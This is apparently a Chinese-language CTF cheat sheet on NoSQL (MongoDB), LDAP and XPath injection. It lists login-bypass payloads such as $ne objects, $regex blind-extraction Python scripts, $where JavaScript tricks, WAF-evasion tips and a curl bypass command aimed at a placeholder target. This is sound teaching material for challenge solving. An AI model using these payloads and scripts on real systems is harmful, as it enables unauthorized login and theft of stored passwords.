---
title: CTF Web - NoSQL / LDAP / XPath 注入
categories:
  - web
topics:
  - NoSQL 注入
  - MongoDB
  - LDAP 注入
  - XPath 注入
  - 盲注
signals:
  - MongoDB
  - "$ne"
  - LDAP
  - XPath
  - 登录绕过
load_when: 题目使用 MongoDB/LDAP/XPath，或 SQL 注入无效但输入被拼进查询时。
---

# CTF Web - NoSQL / LDAP / XPath 注入

> **适用版本**: MongoDB 4.x – 8.x、Express/Mongoose、Java JNDI/LDAP、XPath 1.0
> **最后更新**: 2026-11-29
> **覆盖**: MongoDB 操作符注入、盲注与 `$where`、LDAP 过滤器注入、XPath 注入、绕过与工具
> **参考**: CTF Pal 注入总结、OffensiveQueries、OWASP

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 登录接口 JSON body：`{"username":"admin","password":"..."}`。
- 报错含 `MongoError`、`CastError`、`BSON`。
- 登录页有 `(objectClass=*)` 之类/LDAP 目录服务。
- 输入进入 XPath：`//user[name='...']`。

### 5 分钟检查清单

```bash
# 1. 判断后端：报错、响应差异、header
# 2. JSON 里试对象：{"username":{"$ne":null},"password":{"$ne":null}}
# 3. URL 编码试 $ne/$gt/$regex
# 4. LDAP 试 *)(uid=*))(|(uid=*
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| JSON 接受对象 | NoSQL 操作符注入 |
| 字符串拼接查询 | 经典注入 |
| 报错含 LDAP | 过滤器注入 |
| `$where` 可用 | 可执行 JS |
| 只有布尔差异 | 盲注 |

## 核心知识点

### 1. MongoDB 操作符注入

Express + Mongoose 常见：

```js
User.findOne({ username: req.body.username, password: req.body.password })
```

若 `req.body.username` 是对象：

```json
{"username": {"$ne": null}, "password": {"$ne": null}}
```

或：

```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
```

绕过登录。其他操作符：`$regex`、`$in`、`$nin`、`$exists`、`$where`。

### 2. 盲注提取

```json
{"username": "admin", "password": {"$regex": "^a"}}
```

逐字符猜。脚本：

```python
import requests, string
url = "http://target/login"
known = ""
for _ in range(32):
    for c in string.printable:
        payload = {"username": "admin", "password": {"$regex": "^" + known + c}}
        r = requests.post(url, json=payload)
        if "success" in r.text:
            known += c
            print(known)
            break
```

### 3. `$where` 与 JS 执行

```json
{"$where": "this.username == 'admin' && /^flag/.test(this.password)"}
```

若驱动允许字符串 `$where`，可在 MongoDB 内执行 JS（旧版本可到 RCE，结合 `db.eval`）。现代版本限制较多。

### 4. 参数污染与其他入口

- `username[$ne]=x`（PHP/qs 解析成数组）。
- `?id=1&id=2` 数组注入。
- Cookie/Header 进入查询。
- `$regex` 的 ReDoS 也可作侧信道。

### 5. LDAP 注入

过滤器：

```text
(&(uid=USER)(password=PASS))
```

注入 `USER=*)(uid=*))(|(uid=*`：

```text
(&(uid=*)(uid=*))(|(uid=*)(password=PASS))
```

常见 payload：

```text
*
*)(&
*)(|(password=*)
admin)(&(password=*))
```

盲注：`admin)(&(password=a*))`，按响应差异逐字符。

工具：`ldapsearch` 验证、`JNDIExplorer`（若打到 JNDI）。

### 6. XPath 注入

```text
//user[name='USER' and password='PASS']
```

payload：

```text
' or '1'='1
' or 1=1 or 'a'='a
```

盲注用 `substring`/`string-length`：

```text
' or string-length(//user[1]/password)=8 or 'a'='b
```

### 7. 与 SQL 注入的区别

| 维度 | SQL | NoSQL | LDAP | XPath |
| --- | --- | --- | --- | --- |
| 语法 | `' OR 1=1--` | `$ne` 对象 | `*)(` | `' or 1=1` |
| 盲注 | 布尔/时间 | `$regex` | 过滤器匹配 | `substring` |
| 执行 | 存储过程 | `$where` JS | 无 | 无 |

## 攻击链与解题流程

### Step 1：识别后端

报错信息、响应结构、默认端口（27017/389）。

### Step 2：确认注入形态

- JSON 对象是否被接受。
- URL 参数 `a[$ne]=1` 是否生效。
- 字符串拼接是否有语法错误。

### Step 3：构造绕过

- 登录绕过：`$ne`/`$gt`/`$regex`。
- 数据提取：`$regex` 盲注。
- 命令执行：`$where`（若可用）。

### Step 4：脚本化

用布尔差异写脚本，注意限速与 WAF。

## 常见变体与绕过

- **类型转换**：字符串 `"1"` vs 数字 `1`。
- **WAF 过滤 `$`**：用 `%24`、Unicode、JSON 嵌套。
- **Mongoose 严格模式**：需要 `strictQuery` 关闭或 schema 允许。
- **LDAP 转义**：`\2a` 等编码。
- **XPath 2.0**：函数不同，`matches()` 可用。
- **GraphQL**：参数注入到 resolver 的查询。

## 工具与脚本模板

### NoSQL 登录绕过

```bash
curl -s -X POST http://target/login \
  -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'
```

### $regex 盲注

```python
import requests, string
s = requests.Session()
flag = ""
for i in range(1, 60):
    for c in string.printable:
        p = {"username": "admin", "password": {"$regex": "^" + flag + c}}
        if "Welcome" in s.post("http://target/login", json=p).text:
            flag += c
            print(flag)
            break
```

### LDAP 盲注

```python
import requests
def test(payload):
    r = requests.get("http://target/login", params={"u": payload, "p": "x"})
    return "Welcome" in r.text
prefix = "*)(uid=admin)(&(password="
# 逐字符测试
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 发字符串不发对象 | 操作符被当字面量 | 用 JSON body |
| 驱动转义 `$` | 注入失败 | 试 URL 编码/嵌套 |
| `$where` 被禁 | 报错 | 退回 `$regex` 盲注 |
| LDAP 编码错 | 过滤器不生效 | 用 `\2a` 等转义 |
| 忽略大小写 | 匹配失败 | 用 `$regex` 的 `i` 选项 |
| 盲注太慢 | 超时 | 二分/并行 |

## 进阶方向

- MongoDB 聚合管道注入。
- LDAP + JNDI 到 RCE。
- XPath 到 XXE 组合。
- GraphQL 注入与批量查询。

## 参考来源

- [Injection beyond SQL: NoSQL, LDAP, XPath](https://ctfpal.com/blog/injection-beyond-sql) — 访问于 2026-11-29
- [OffensiveQueries payload 集](https://github.com/foxcornlab/OffensiveQueries) — 访问于 2026-11-29
- [OWASP NoSQL 注入](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.4-Testing_for_NoSQL_Injection) — 访问于 2026-11-29
- [OWASP LDAP 注入](https://owasp.org/www-community/attacks/LDAP_Injection) — 访问于 2026-11-29
- [MongoDB 查询操作符](https://www.mongodb.com/docs/manual/reference/operator/query/) — 访问于 2026-11-29
